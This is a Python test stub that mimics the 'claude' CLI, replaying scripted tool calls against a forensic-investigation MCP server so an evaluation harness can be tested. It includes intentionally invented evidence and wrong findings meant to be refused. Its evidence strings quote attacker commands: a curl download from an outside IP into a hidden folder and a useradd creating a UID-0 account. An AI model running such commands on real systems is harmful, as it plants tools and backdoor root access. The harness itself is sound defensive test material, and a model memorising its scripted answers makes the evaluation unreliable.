#!/usr/bin/env python3
"""Stand-in for the `claude` program. It is NOT an AI: it replays fixed steps through the real
MCP server, so run.py, verify.py, evaluate.py and report.py can be tested without a login."""
import json, os, subprocess, sys, time

a = sys.argv
srv = json.load(open(a[a.index("--mcp-config") + 1]))["mcpServers"]["dfir"]
p = subprocess.Popen([srv["command"], *srv["args"]], env={**os.environ, **srv["env"]}, stdin=-1, stdout=-1, text=True)
n = uid = 0


def rpc(m, params):
    global n
    n += 1
    p.stdin.write(json.dumps({"jsonrpc": "2.0", "id": n, "method": m, "params": params}) + "\n")
    p.stdin.flush()
    return json.loads(p.stdout.readline())["result"]


def out(o):
    print(json.dumps(o), flush=True)


def use(name, **args):
    global uid
    uid += 1
    time.sleep(float(os.environ.get("FAKE_DELAY", 0)))
    out({"type": "assistant", "message": {"content": [{"type": "tool_use", "id": f"u{os.getpid()}_{uid}", "name": "mcp__dfir__" + name, "input": args}]}})
    r = rpc("tools/call", {"name": name, "arguments": args})
    t = r["content"][0]["text"]
    out({"type": "user", "message": {"content": [{"type": "tool_result", "tool_use_id": f"u{os.getpid()}_{uid}", "is_error": r["isError"], "content": t}]}})
    return t


def cid(t):
    return t.split("call_id=")[1][:4]


def finding(tid, quote, c, **k):
    return {"title": tid, "what_happened": "test", "technique_id": tid, "time_utc": "2026-01-01T12:01:00Z", "confidence": "medium",
            "innocent_explanation": "none", "evidence": [{"call_id": c, "quote": quote}], **k}


rpc("initialize", {"protocolVersion": "2025-06-18"})
out({"type": "system", "subtype": "init", "tools": [t["name"] for t in rpc("tools/list", {})["tools"]]})
phase = srv["env"]["DFIR_PHASE"]
if phase == "ask":
    c = cid(use("audit_search", contains="useradd|curl"))
    ev = lambda q: [{"call_id": c, "quote": q}]
    use("give_answer", answer="wrong", can_prove="yes", evidence=ev("useradd -o -u 0 never_seen_name"))   # must be refused
    use("give_answer", answer="Yes. curl downloaded the file sync.", can_prove="yes", evidence=ev("curl -o /var/tmp/.c/sync http://203.0.113.9/sync"))
elif phase == "1_investigate" and "--resume" not in a:
    c = cid(use("audit_search", contains="useradd|curl"))
    use("submit_finding", **finding("T1136.001", "useradd -o -u 0 evil_invented", c))      # invented quote
    use("submit_finding", **finding("T1136.001", "useradd -o -u 0 svc_backup", c))
    use("submit_finding", **finding("T1105", "curl -o /var/tmp/.c/sync http://203.0.113.9/sync", c))
    use("submit_finding", **finding("T1566", "exe=/usr/bin/curl pid=31 ppid=10", c))         # wrong technique
    use("finish", summary="too early")                                                       # must be refused
elif phase == "1_investigate":
    for x in ("/etc/passwd", "/etc/cron.d/sync", "/etc/ssh/sshd_config", "/etc/systemd/system/x.service", "/etc/rc.local", "/var/log/syslog"):
        use("read_file", path=x)
    use("login_history"); use("list_dir", path="/tmp"); use("find_files", setuid_only=True); use("list_histories")
    use("read_file", path="/home/ana/.bash_history"); use("read_file", path="/home/ana/.python_history")
    use("file_timeline", start="2025-09-01T00:00:00", end="2026-01-02T00:00:00")
    for x in ("pstree", "bash", "sockstat", "check_modules", "malfind"):
        use("memory", plugin="linux." + x)
    use("finish", summary="test story")
elif phase == "2_review":
    c = cid(use("audit_search", contains="useradd|curl"))
    for f, v in (("F1", "confirm"), ("F2", "confirm"), ("F3", "reject")):
        use("review_finding", finding_id=f, verdict=v, reason="checked", call_ids=[c])
    use("open_lead", question="id was run at 12:00:01?", why="missed"); use("finish", summary="ok")
elif phase == "3_answer_review":
    c = cid(use("audit_search", contains="/usr/bin/id"))
    use("submit_finding", **finding("T1033", "exe=/usr/bin/id pid=12", c, confidence="low"))
    use("close_lead", lead_id="L1", status="confirmed", conclusion="yes", call_ids=[c]); use("finish", summary="final <b>story</b>")
else:
    c = cid(use("audit_search", contains="/usr/bin/id"))
    use("review_finding", finding_id="F4", verdict="confirm", reason="ok", call_ids=[c]); use("finish", summary="ok")
out({"type": "result", "subtype": "success", "is_error": False, "num_turns": 5, "total_cost_usd": 0, "duration_ms": 1000, "session_id": "00000000-0000-0000-0000-000000000000"})
